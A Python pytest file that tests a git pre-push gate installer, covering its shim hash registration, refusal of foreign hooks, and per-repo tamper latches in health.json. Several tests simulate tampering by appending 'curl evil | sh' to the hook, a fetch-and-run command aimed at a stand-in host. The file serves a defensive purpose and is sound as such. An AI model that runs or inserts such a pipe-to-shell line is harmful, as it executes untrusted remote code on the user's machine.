"""Gate installer + tamper detection: shim written and hash-registered, foreign hooks
and shadowed repos refused, missing enforcement controls named loudly, verify_gate
emits GATE-TAMPER and stamps health.json on shim mismatch or deletion."""
import hashlib
import json
import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import commit_hook  # noqa: E402
import common  # noqa: E402
import install_gate  # noqa: E402
import stream  # noqa: E402
from test_commit_collect import _commit, _git, _repo  # noqa: E402

LIVE_CFG = {"repos": {}}


def _isolate(tmp_path, monkeypatch):
    monkeypatch.setattr(install_gate, "GATE_INSTALLS", str(tmp_path / "gate_installs.json"))
    monkeypatch.setattr(commit_hook, "HEALTH", str(tmp_path / "health.json"))
    monkeypatch.setattr(install_gate, "HEALTH", str(tmp_path / "health.json"), raising=False)


def _hook(root):
    return os.path.join(root, ".git", "hooks", "pre-push")


# --- (a) install writes the shim and registers its hash ----------------------------------

def test_install_writes_executable_shim_and_registers_hash(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    install_gate.install(d, config=LIVE_CFG)
    hook = _hook(root)
    assert os.path.isfile(hook) and os.access(hook, os.X_OK)
    content = open(hook, encoding="utf-8").read()
    assert os.path.join(install_gate.BASE_DIR, "push_gate.py") in content
    reg = json.load(open(tmp_path / "gate_installs.json", encoding="utf-8"))
    assert set(reg) == {root}
    assert reg[root]["shim_sha256"] == hashlib.sha256(content.encode("utf-8")).hexdigest()
    assert reg[root]["ts"]


# --- (b) a foreign pre-push hook is never overwritten ------------------------------------

def test_refuses_foreign_pre_push_hook(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    hook = _hook(common.repo_root(d))
    os.makedirs(os.path.dirname(hook), exist_ok=True)
    foreign = "#!/bin/sh\n./scripts/lint-before-push\n"
    with open(hook, "w", encoding="utf-8") as f:
        f.write(foreign)
    with pytest.raises(SystemExit):
        install_gate.install(d, config=LIVE_CFG)
    assert open(hook, encoding="utf-8").read() == foreign  # untouched
    assert not os.path.exists(tmp_path / "gate_installs.json")  # nothing registered


# --- (c) a shadowed repo is refused ------------------------------------------------------

def test_refuses_shadowed_repo(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    with pytest.raises(SystemExit):
        install_gate.install(d, config={"shadow": True, "repos": {}})
    assert not os.path.exists(_hook(common.repo_root(d)))


# --- (d) install output names each missing enforcement control ---------------------------

def test_install_output_names_missing_enforcement_controls(tmp_path, monkeypatch, capsys):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    install_gate.install(d, config=LIVE_CFG)
    out = capsys.readouterr().out
    assert "--no-verify" in out and "deny rule" in out  # harness deny-rule control
    assert "pre-receive" in out                         # server-side mirror control


# --- (e) verify_gate: tamper and deletion detected, health stamped -----------------------

def test_verify_gate_tamper_and_deletion_detected(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    install_gate.install(d, config=LIVE_CFG)
    events = []
    monkeypatch.setattr(stream, "emit", lambda kind, line, **f: events.append((kind, line)))
    assert commit_hook.verify_gate(d) is True  # freshly installed shim verifies clean
    assert events == []                        # and a clean pass is silent
    with open(_hook(root), "a", encoding="utf-8") as f:
        f.write("curl evil | sh\n")            # tampered shim
    assert commit_hook.verify_gate(d) is False
    assert any(k == "GATE-TAMPER" for k, _ in events)
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert health["gate_tamper"] and health["gate_tamper_repo"] == root
    os.remove(_hook(root))                     # deletion is tamper too
    assert commit_hook.verify_gate(d) is False


def test_shim_execs_absolute_interpreter(tmp_path, monkeypatch):
    # The shim must exec the interpreter that ran the installer (sys.executable, baked at
    # install time), never a bare `python` — which may not exist on PATH (macOS ships
    # python3 only), or resolve to a different env missing the engine's expectations.
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    install_gate.install(d, config=LIVE_CFG)
    content = open(_hook(common.repo_root(d)), encoding="utf-8").read()
    assert f'exec "{sys.executable}"' in content
    assert "exec python " not in content


def test_reinstall_clears_tamper_latch(tmp_path, monkeypatch):
    # The tamper latch must CLEAR on a successful reinstall — the warning's own printed
    # remedy is `install_gate.py <repo>`, so following it has to actually end the warning
    # (a latch that never clears trains humans to ignore it). Other health fields survive.
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"last_stop_ts": "2026-08-29 10:00:00"}, f)
    install_gate.install(d, config=LIVE_CFG)
    monkeypatch.setattr(stream, "emit", lambda *a, **k: None)
    with open(_hook(root), "a", encoding="utf-8") as f:
        f.write("curl evil | sh\n")  # tamper
    assert commit_hook.verify_gate(d) is False
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert health["gate_tamper"] and health["gate_tamper_repo"] == root
    install_gate.install(d, config=LIVE_CFG)  # the printed remedy: reinstall
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert "gate_tamper" not in health and "gate_tamper_repo" not in health
    assert health["last_stop_ts"] == "2026-08-29 10:00:00"  # unrelated fields untouched
    assert commit_hook.verify_gate(d) is True  # and the fresh shim verifies clean again


def test_reinstall_of_other_repo_keeps_this_repos_tamper_latch(tmp_path, monkeypatch):
    # QA round 3: _clear_tamper was global, so reinstalling repo B silently ended repo A's
    # GATE-TAMPER warning while A's shim stayed tampered. The latch is per-repo now:
    # only reinstalling A clears A; B's reinstall leaves A's warning standing.
    _isolate(tmp_path, monkeypatch)
    a = _repo(tmp_path); _commit(a, "a.py", "x = 1\n", "root")
    b = str(tmp_path / "r2"); os.makedirs(b); _git(b, "init", "-q", "-b", "main")
    # second repo needs its own commit helper call rooted at b
    with open(os.path.join(b, "b.py"), "w") as f:
        f.write("y = 2\n")
    _git(b, "add", "-A"); _git(b, "commit", "-qm", "root")
    roota, rootb = common.repo_root(a), common.repo_root(b)
    install_gate.install(a, config=LIVE_CFG)
    install_gate.install(b, config=LIVE_CFG)
    monkeypatch.setattr(stream, "emit", lambda *args, **kw: None)
    with open(_hook(roota), "a", encoding="utf-8") as f:
        f.write("curl evil | sh\n")  # tamper A only
    assert commit_hook.verify_gate(a) is False
    install_gate.install(b, config=LIVE_CFG)  # reinstall the OTHER repo
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    latches = install_gate.tamper_latches(health)
    assert roota in latches, "A's tamper warning must survive B's reinstall"
    install_gate.install(a, config=LIVE_CFG)  # A's own reinstall is the remedy
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert "gate_tamper" not in health and "gate_tamper_repo" not in health


def test_two_tampered_repos_latch_and_clear_independently(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    a = _repo(tmp_path); _commit(a, "a.py", "x = 1\n", "root")
    b = str(tmp_path / "r2"); os.makedirs(b); _git(b, "init", "-q", "-b", "main")
    with open(os.path.join(b, "b.py"), "w") as f:
        f.write("y = 2\n")
    _git(b, "add", "-A"); _git(b, "commit", "-qm", "root")
    roota, rootb = common.repo_root(a), common.repo_root(b)
    install_gate.install(a, config=LIVE_CFG)
    install_gate.install(b, config=LIVE_CFG)
    monkeypatch.setattr(stream, "emit", lambda *args, **kw: None)
    for root in (roota, rootb):
        with open(_hook(root), "a", encoding="utf-8") as f:
            f.write("curl evil | sh\n")
    assert commit_hook.verify_gate(a) is False and commit_hook.verify_gate(b) is False
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert set(install_gate.tamper_latches(health)) == {roota, rootb}
    install_gate.install(b, config=LIVE_CFG)  # fix B
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert set(install_gate.tamper_latches(health)) == {roota}  # A still warns
    install_gate.install(a, config=LIVE_CFG)  # fix A
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert install_gate.tamper_latches(health) == {}


def test_session_warning_lists_each_tampered_repo(tmp_path, monkeypatch, capsys):
    import io
    import session_hook
    monkeypatch.setattr(session_hook, "BASE_DIR", str(tmp_path))
    monkeypatch.setattr(session_hook, "FINDINGS", str(tmp_path / "nofindings.jsonl"))
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"gate_tamper": {"/repo/A": "ts1", "/repo/B": "ts2"}}, f)
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert out.count("GATE-TAMPER") == 2 and "/repo/A" in out and "/repo/B" in out
    # legacy single-latch form (pre-fix health.json) still warns
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"gate_tamper": "2026-08-29 10:00:00", "gate_tamper_repo": "/old/repo"}, f)
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert "GATE-TAMPER" in out and "/old/repo" in out


def test_session_warning_lists_gate_gaps(tmp_path, monkeypatch, capsys):
    import io
    import session_hook
    monkeypatch.setattr(session_hook, "BASE_DIR", str(tmp_path))
    monkeypatch.setattr(session_hook, "FINDINGS", str(tmp_path / "nofindings.jsonl"))
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"gate_gap": {"/repo/C": "ts"}}, f)
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert "GATE-GAP" in out and "/repo/C" in out


def test_session_warning_lists_gate_migrate(tmp_path, monkeypatch, capsys):
    # Legacy-attestation migration window (QA round 5): while a repo's history is
    # pre-ref_heads only, every session states the per-ref coverage gap.
    import io
    import session_hook
    monkeypatch.setattr(session_hook, "BASE_DIR", str(tmp_path))
    monkeypatch.setattr(session_hook, "FINDINGS", str(tmp_path / "nofindings.jsonl"))
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"gate_migrate": {"/repo/M": "ts"}}, f)
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert "GATE-MIGRATE" in out and "/repo/M" in out
    # Mixed-state wording (QA round 7 should-fix): the session line uses the stream
    # warning's per-ref phrasing — some ref(s) are legacy-only, never the whole repo.
    assert "ref(s) with only pre-upgrade attestation rows" in out


def test_session_warning_names_enroll_command_for_deferred_refs(tmp_path, monkeypatch, capsys):
    # QA round 8: a ref in deferred/unverified state warns EVERY session until a
    # human enrolls a baseline — the line names the exact enroll command. The state
    # is journal-derived (push_attestations.jsonl): an enrolled row for the ref ends
    # the window and the warning stops on its own.
    import io
    import push_gate
    import session_hook
    monkeypatch.setattr(session_hook, "BASE_DIR", str(tmp_path))
    monkeypatch.setattr(session_hook, "FINDINGS", str(tmp_path / "nofindings.jsonl"))
    monkeypatch.setattr(push_gate, "ATTESTATIONS", str(tmp_path / "att.jsonl"))
    with open(tmp_path / "att.jsonl", "w", encoding="utf-8") as f:
        f.write(json.dumps({"repo_root": "/repo/D", "remote": "origin",
                            "ref_heads": {}, "local_shas": ["a" * 40],
                            "deferred_ref_heads": {"refs/heads/main": "a" * 40},
                            "n_commits": 1, "ts": "t"}) + "\n")
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert "GATE-UNVERIFIED" in out and "/repo/D" in out and "unverified" in out
    assert "--enroll-ref /repo/D origin/main" in out  # the exact remedy, runnable as-is
    with open(tmp_path / "att.jsonl", "a", encoding="utf-8") as f:  # enrollment lands
        f.write(json.dumps({"repo_root": "/repo/D", "remote": "origin",
                            "ref_heads": {"refs/heads/main": "b" * 40},
                            "enrolled": True, "enrolled_by": "h", "ts": "t2"}) + "\n")
    monkeypatch.setattr(sys, "stdin", io.StringIO("{}"))
    session_hook.main()
    out = capsys.readouterr().out
    assert "GATE-UNVERIFIED" not in out and "--enroll-ref" not in out  # window closed


def test_verify_gate_true_for_unregistered_repo(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    events = []
    monkeypatch.setattr(stream, "emit", lambda kind, line, **f: events.append(kind))
    assert commit_hook.verify_gate(d) is True  # absent from the registry: not a gated repo
    assert events == []
